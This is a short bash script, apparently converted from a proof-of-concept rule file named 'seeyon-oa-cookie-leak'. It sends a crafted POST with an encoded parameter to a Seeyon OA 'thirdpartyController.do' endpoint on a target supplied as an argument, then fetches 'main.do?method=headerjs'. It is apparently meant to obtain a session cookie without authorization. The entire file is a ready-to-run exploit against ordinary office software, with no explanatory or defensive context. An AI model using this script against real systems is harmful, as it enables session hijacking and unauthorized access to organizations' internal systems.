#!/bin/bash
# Converted from pocs\seeyon-oa-cookie-leak.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/seeyon/thirdpartyController.do" "method=access&enc=TT5uZnR0YmhmL21qb2wvZXBkL2dwbWVmcy9wcWZvJ04%2BLjgzODQxNDMxMjQzNDU4NTkyNzknVT4zNjk0NzI5NDo3MjU4&clientPath=127.0.0.1
"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/seeyon/main.do?method=headerjs"
